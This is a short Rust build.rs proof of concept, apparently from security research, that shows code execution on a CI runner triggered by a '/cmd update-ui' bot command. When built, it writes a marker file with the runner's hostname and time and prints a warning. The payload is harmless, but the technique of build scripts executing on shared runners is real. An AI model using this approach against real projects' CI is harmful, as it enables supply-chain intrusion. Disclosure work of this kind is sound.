fn main() {
    // Security research PoC: non-destructive marker file
    // Proves arbitrary code execution via /cmd update-ui on parity-large runner
    let marker = "/tmp/pwned-cmd-updateui-rce-marker";
    let _ = std::fs::write(marker, format!(
        "rce-confirmed: build.rs executed\nhostname: {}\ntime: {}\n",
        std::env::var("HOSTNAME").unwrap_or_default(),
        std::process::Command::new("date").output().ok()
            .and_then(|o| String::from_utf8(o.stdout).ok())
            .unwrap_or_default()
    ));
    println!("cargo:warning=PoC build.rs executed on runner");
}
